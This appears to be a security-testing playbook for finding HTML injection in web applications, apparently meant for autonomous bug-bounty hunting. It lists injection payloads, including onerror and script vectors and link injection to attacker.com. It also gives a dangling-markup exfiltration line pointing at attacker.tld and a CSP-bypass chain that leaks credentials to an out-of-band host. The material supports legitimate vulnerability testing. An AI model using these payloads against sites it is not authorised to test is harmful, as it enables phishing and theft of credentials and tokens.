---
name: hunt-html-injection
description: "Hunt HTML Injection — user-supplied input is rendered as raw HTML in the response without sanitisation, allowing an attacker to inject arbitrary HTML tags (but not necessarily JavaScript). Lower severity than XSS but enables phishing, UI manipulation, and credential harvesting via injected forms. Use when testing text-display surfaces (search results, profile fields, comments, error messages, feedback forms). For markup that executes JavaScript, escalate to hunt-xss."
sources: hackerone_public, public_research
report_count: 7
---

## What is HTML Injection

HTML Injection occurs when user input is inserted into a page's HTML without escaping, so injected tags are rendered by the browser as markup rather than displayed as literal text. Unlike XSS, the injected content does not require JavaScript execution — injecting `<b>`, `<h1>`, `<a>`, `<img>`, or `<form>` tags is sufficient.

**To PROVE impact unambiguously, escalate to an active vector carrying a unique numeric canary** — e.g. `"><img src=x onerror=alert(91234)>` or `<svg onload=alert(91234)>`. A distinctive 4+ digit number (not `alert(1)`) distinguishes YOUR reflected injection from the example payloads practice pages embed in their own hint text. Proof = the raw, unescaped vector with your canary appears in the response.

**Impact:**
- Phishing via injected `<form>` or `<a href="attacker.com">` tags
- UI defacement — `<h1>HACKED</h1>` renders visually on the page
- Credential harvesting via injected login forms
- Redirect via `<meta http-equiv="refresh">`
- Stepping stone to XSS (may be blocked by WAF on `<script>` but not `<img onerror>`)
- **Dangling-markup exfiltration** — even with `<script>` and event handlers filtered, an *unterminated* tag can capture page content that follows it. Inject `<img src='//attacker.tld/log?html=` (no closing quote/`>`); the browser treats everything up to the next `'` as the URL, leaking any CSRF token, secret, or PII rendered after your injection point to your server. Works where full XSS is blocked but raw `<` is reflected.
- **Email/notification-context injection** — a field reflected unescaped into a transactional email (signup confirmation, admin alert, support-chat transcript) renders injected `<a>`/`<img>`/dangling markup in the *recipient's* inbox — an audience the web UI can't reach, and often the only place HTML is rendered unfiltered. Inject into name/subject/comment, then read the raw email source. Disclosed class: <https://hackerone.com/reports/1935628>, <https://hackerone.com/reports/3556892>.

## Attack Surface

Any input that is reflected or stored and then displayed in an HTML context:
- Search boxes (`?q=`)
- Comments, feedback, reviews
- Profile fields (name, bio, username)
- Error messages (`?error=`, `?message=`)
- Subject / body of contact forms
- Admin-visible fields (ticket titles, usernames in logs)

## Autonomous Testing Priority

**Inject a recognisable HTML tag with a unique canary string. Unescaped angle brackets in the response = confirmed injection.**

**Pattern 1 — Basic HTML tag injection:**
```
<b>CANARY</b>
"><b>CANARY</b>
```
Use a unique string as CANARY (something distinct to this test run). **Proof:** the response contains `<b>CANARY` with literal `<` angle brackets — not `&lt;b&gt;CANARY`. A properly encoded app would escape `<` to `&lt;`.

**Try multiple tag types when `<b>` is filtered:**
- `<h1>CANARY</h1>` — heading tag (often less filtered)
- `<img src=x onerror=CANARY>` — attribute context
- `<a href="https://attacker.com">click</a>` — link injection (phishing proof)

**For stored injection:** inject into the storage endpoint, then GET the page where the value is displayed and check for unescaped tags.

**Escalate immediately:** if `<b>` injection works, try `<script>alert(1)</script>` — the same unsanitised input may allow full XSS.

## Proof

Confirmed when your injected tag appears in the response body with literal `<` angle brackets (not HTML-encoded). A safe app renders `&lt;b&gt;CANARY&lt;/b&gt;`; a vulnerable app renders `<b>CANARY</b>`.

## Distinguishing HTML Injection from XSS

- HTML injection: `<b>text</b>` renders as **text** in the browser — no JS execution needed.
- XSS: `<script>alert(1)</script>` executes JavaScript.

Some WAFs block `<script>` but pass `<b>` or `<img>` — start with non-script tags, then escalate.

## CSP-resistant form injection (no script execution needed)

When a strict CSP blocks every script gadget, HTML injection into a login-style page can still leak credentials, because `form-action` is a separate directive from `default-src`/`script-src` and is commonly left unset or scoped to `'self'`; a `<meta http-equiv="refresh">` navigation is also unaffected by CSP. Pattern, generalised from PortSwigger Research's "Blind trust: stealing credentials through CSP" (Gareth Heyes, 11 Nov 2026, <https://portswigger.net/research/blind-trust-stealing-credentials-through-csp>):

1. Check the page's effective CSP for `form-action`; if absent (inherits nothing) or `'self'`, injected forms can submit without violating the policy.
2. Inject a `<form>` with no `action` attribute, so it submits as a GET back to the same URL, carrying the victim's credential fields in the query string once filled in.
3. Add a second-stage payload (e.g. via a same-named hidden field/textarea) that sets `<meta name="referrer" content="unsafe-url">` and a delayed `<meta http-equiv="refresh" content="...;url=https://OOB-host/">`.
4. On submit, the credential-bearing URL is reflected back as live markup; the referrer policy forces the full URL (including the query string) into the `Referer` header of the subsequent refresh navigation, which an out-of-band listener captures.

Confirm the chain only via an OOB collaborator receiving the Referer with the credential marker — not a same-browser observation. Chains to `hunt-csp-bypass`-style notes inside `hunt-xss` and to `hunt-ato`.
